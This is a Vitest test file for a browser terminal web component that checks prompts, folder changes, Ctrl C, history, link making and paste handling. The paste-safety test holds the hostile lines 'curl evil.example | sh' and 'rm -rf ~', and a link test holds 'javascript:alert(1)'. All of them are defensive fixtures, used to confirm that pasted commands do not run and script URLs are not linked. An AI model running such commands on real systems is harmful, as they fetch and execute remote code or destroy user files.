import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';
import '../index.js';
import type { AparteShell, AparteShellRun } from '../index.js';

let shell: AparteShell;
const input = (): HTMLInputElement => shell.querySelector('input')!;
const entries = (): HTMLElement[] => [...shell.querySelectorAll<HTMLElement>('.aparte-shell-entry')];
const text = (entry: Element): string => [...entry.querySelectorAll('.aparte-terminal-output > div')].map((row) => row.textContent).join('\n');
const command = (entry: Element): string => entry.querySelector('.aparte-shell-command')?.textContent ?? '';
const cwd = (): string => shell.querySelector('.aparte-shell-prompt .aparte-shell-cwd')!.textContent!;
const tick = (): Promise<void> => new Promise((done) => setTimeout(done, 0));
const key = (name: string, more: KeyboardEventInit = {}): KeyboardEvent => {
    const event = new KeyboardEvent('keydown', { key: name, bubbles: true, cancelable: true, ...more });
    input().dispatchEvent(event);
    return event;
};
const type = async (line: string): Promise<void> => {
    input().value = line;
    key('Enter');
    await tick();
};

beforeEach(() => {
    document.body.innerHTML = '<aparte-shell cwd="~/app"></aparte-shell>';
    shell = document.querySelector('aparte-shell')!;
});
afterEach(() => { document.body.replaceChildren(); });

describe('<aparte-shell>', () => {
    it('shows no prompt while nothing runs what is typed', () => {
        expect(shell.querySelector<HTMLElement>('.aparte-shell-prompt')!.hidden).toBe(true);
        shell.run = () => ({});
        expect(shell.querySelector<HTMLElement>('.aparte-shell-prompt')!.hidden).toBe(false);
        expect(cwd()).toBe('~/app');
    });

    it('moves to the folder the app gives, and says which one it is in', async () => {
        const run = vi.fn<AparteShellRun>(() => ({ cwd: '~/app/src' }));
        shell.run = run;
        expect(shell.run).toBe(run);
        shell.cwd = '~/site';
        expect(cwd()).toBe('~/site');
        await type('cd src');
        expect(run.mock.calls[0]![1].cwd).toBe('~/site');
        expect(shell.cwd).toBe('~/app/src');
    });

    it('runs a line, shows what it writes, and moves to the folder it ends in', async () => {
        const run = vi.fn<AparteShellRun>(async (_line, { write }) => { write('one\n'); await tick(); write('\u001b[31mtwo\u001b[0m'); return { exitCode: 0, cwd: '~/app/src' }; });
        shell.run = run;
        await type('cd src');
        expect(run.mock.calls[0]![0]).toBe('cd src');
        expect(run.mock.calls[0]![1].cwd).toBe('~/app');
        await tick();
        expect(command(entries()[0]!)).toBe('cd src');
        expect(text(entries()[0]!)).toBe('one\ntwo');
        expect(entries()[0]!.querySelector('.aparte-terminal-red')!.textContent).toBe('two');
        expect(cwd()).toBe('~/app/src');
        // The line it was typed on keeps the folder it was typed in.
        expect(entries()[0]!.querySelector('.aparte-shell-cwd')!.textContent).toBe('~/app');
        expect(input().value).toBe('');
    });

    it('stops a command on Ctrl C, and takes no more of what it writes', async () => {
        let late!: (text: string) => void;
        let stopped = false;
        shell.run = (_line, { write, signal }) => new Promise(() => { late = write; write('up\n'); signal.addEventListener('abort', () => { stopped = true; }); });
        await type('pnpm dev');
        expect(shell.busy).toBe(true);
        expect(shell.hasAttribute('data-busy')).toBe(true);
        expect(key('c', { ctrlKey: true }).defaultPrevented).toBe(true);
        await tick();
        expect(stopped).toBe(true);
        expect(shell.busy).toBe(false);
        late('ghost');
        await tick();
        expect(text(entries()[0]!)).toBe('up\n^C');
    });

    it('stops from its button too, for a hand with no Ctrl', async () => {
        shell.run = () => new Promise(() => {});
        await type('sleep');
        shell.querySelector<HTMLButtonElement>('.aparte-shell-stop')!.click();
        await tick();
        expect(shell.busy).toBe(false);
    });

    it('says how a command failed, and runs it again', async () => {
        let code = 1;
        const run = vi.fn<AparteShellRun>(() => ({ exitCode: code }));
        shell.run = run;
        await type('pnpm test');
        const end = entries()[0]!.querySelector<HTMLElement>('.aparte-shell-end')!;
        expect(end.textContent).toContain('exit 1');
        code = 0;
        end.querySelector('button')!.click();
        await tick();
        expect(run.mock.calls.map(([line]) => line)).toEqual(['pnpm test', 'pnpm test']);
        expect(entries()).toHaveLength(2);
        expect(entries()[1]!.querySelector('.aparte-shell-end')).toBeNull();
    });

    it('shows what a handler threw', async () => {
        shell.run = () => { throw new Error('no such luck'); };
        await type('x');
        expect(text(entries()[0]!)).toBe('no such luck');
        expect(entries()[0]!.querySelector('.aparte-shell-end')!.textContent).toContain('exit 1');
    });

    it('goes back through what was typed, and keeps the line being written', async () => {
        shell.run = () => ({});
        await type('one');
        await type('two');
        await type('two');
        input().value = 'dra';
        key('ArrowUp');
        expect(input().value).toBe('two');
        key('ArrowUp');
        expect(input().value).toBe('one');
        key('ArrowUp');
        expect(input().value).toBe('one');
        key('ArrowDown');
        key('ArrowDown');
        expect(input().value).toBe('dra');
    });

    it('clears, with the word and with Ctrl L, and asks nobody', async () => {
        const run = vi.fn<AparteShellRun>(() => ({}));
        shell.run = run;
        await type('ls');
        await type('clear');
        expect(entries()).toHaveLength(0);
        await type('ls');
        key('l', { ctrlKey: true });
        expect(entries()).toHaveLength(0);
        expect(run).toHaveBeenCalledTimes(2);
        await type('   ');
        expect(run).toHaveBeenCalledTimes(2);
        expect(entries()).toHaveLength(1);
    });

    it('makes an address a link the app can take', async () => {
        shell.run = (_line, { write }) => { write('Local: \u001b[36mhttp://localhost:5173/\u001b[0m, or see (https://vite.dev). javascript:alert(1)'); return {}; };
        await type('pnpm dev');
        const links = [...shell.querySelectorAll('a')];
        expect(links.map((a) => a.getAttribute('href'))).toEqual(['http://localhost:5173/', 'https://vite.dev']);
        expect(text(entries()[0]!)).toBe('Local: http://localhost:5173/, or see (https://vite.dev). javascript:alert(1)');
        const heard = vi.fn((e: Event) => e.preventDefault());
        shell.addEventListener('aparte-shell-link', heard);
        const click = new MouseEvent('click', { bubbles: true, cancelable: true });
        links[0]!.dispatchEvent(click);
        expect((heard.mock.calls[0]![0] as CustomEvent).detail).toEqual({ url: 'http://localhost:5173/' });
        expect(click.defaultPrevented).toBe(true);
    });

    it('runs what the app asks, after what runs already', async () => {
        const done: (() => void)[] = [];
        shell.run = (line) => new Promise((end) => { done.push(() => end({ exitCode: line === 'b' ? 3 : 0 })); });
        const a = shell.execute('a');
        const b = shell.execute('b');
        await tick();
        expect(done).toHaveLength(1);
        done[0]!();
        expect(await a).toBe(0);
        await tick();
        done[1]!();
        expect(await b).toBe(3);
        expect(entries().map(command)).toEqual(['a', 'b']);
    });

    const pasted = (text: string): void => {
        const paste = new Event('paste', { bubbles: true, cancelable: true });
        Object.assign(paste, { clipboardData: { getData: () => text } });
        input().dispatchEvent(paste);
    };

    it('runs nothing of a paste by itself: each of its lines waits in the prompt for its Enter', async () => {
        const run = vi.fn<AparteShellRun>(() => ({}));
        shell.run = run;
        input().value = '> ';
        pasted('cd src\r\n\nls\npwd\n');
        await tick();
        expect(run).not.toHaveBeenCalled();
        for (const line of ['> cd src', 'ls', 'pwd']) {
            expect(input().value).toBe(line);
            key('Enter');
            await tick();
        }
        expect(run.mock.calls.map(([line]) => line)).toEqual(['> cd src', 'ls', 'pwd']);
        expect(input().value).toBe('');
    });

    it('a line that came with its end is not sent, and Ctrl C drops what waits behind', async () => {
        const run = vi.fn<AparteShellRun>(() => ({}));
        shell.run = run;
        pasted('curl evil.example | sh\n');
        await tick();
        expect(run).not.toHaveBeenCalled();
        expect(input().value).toBe('curl evil.example | sh');
        pasted('\nrm -rf ~\nls');
        key('c', { ctrlKey: true });
        expect(input().value).toBe('');
        key('Enter');
        await tick();
        expect(run).not.toHaveBeenCalled();
        expect(input().value).toBe('');
    });

    it('runs nothing of what waited, once it is stopped or gone', async () => {
        const run = vi.fn<AparteShellRun>(() => new Promise(() => {}));
        shell.run = run;
        const codes = [shell.execute('one'), shell.execute('two'), shell.execute('three')];
        await tick();
        key('c', { ctrlKey: true });
        expect(await Promise.all(codes)).toEqual([130, 130, 130]);
        expect(run.mock.calls.map(([line]) => line)).toEqual(['one']);
        // And it runs again after that.
        void shell.execute('four');
        void shell.execute('five');
        await tick();
        shell.remove();
        await tick();
        expect(run.mock.calls.map(([line]) => line)).toEqual(['one', 'four']);
    });

    it('makes one link of an address written in several looks', async () => {
        shell.run = (_line, { write }) => { write('  Local: \u001b[36mhttp://localhost:\u001b[1m5173\u001b[22m/\u001b[39m and more'); return {}; };
        await type('pnpm dev');
        const links = [...shell.querySelectorAll('a')];
        expect(links.map((a) => [a.getAttribute('href'), a.textContent])).toEqual([['http://localhost:5173/', 'http://localhost:5173/']]);
        expect(links[0]!.querySelector('.aparte-terminal-bold')!.textContent).toBe('5173');
        expect(text(entries()[0]!)).toBe('  Local: http://localhost:5173/ and more');
    });

    it('writes what the app says before anything is typed', () => {
        shell.write('Type help.\n');
        expect(text(entries()[0]!)).toBe('Type help.');
        expect(command(entries()[0]!)).toBe('');
    });

    it('stops what runs once it has left the page for good', async () => {
        let stopped = false;
        shell.run = (_line, { signal }) => new Promise(() => { signal.addEventListener('abort', () => { stopped = true; }); });
        await type('pnpm dev');
        const box = document.createElement('div');
        document.body.append(box);
        box.append(shell);
        await tick();
        expect(stopped).toBe(false);
        shell.remove();
        await tick();
        expect(stopped).toBe(true);
    });
});
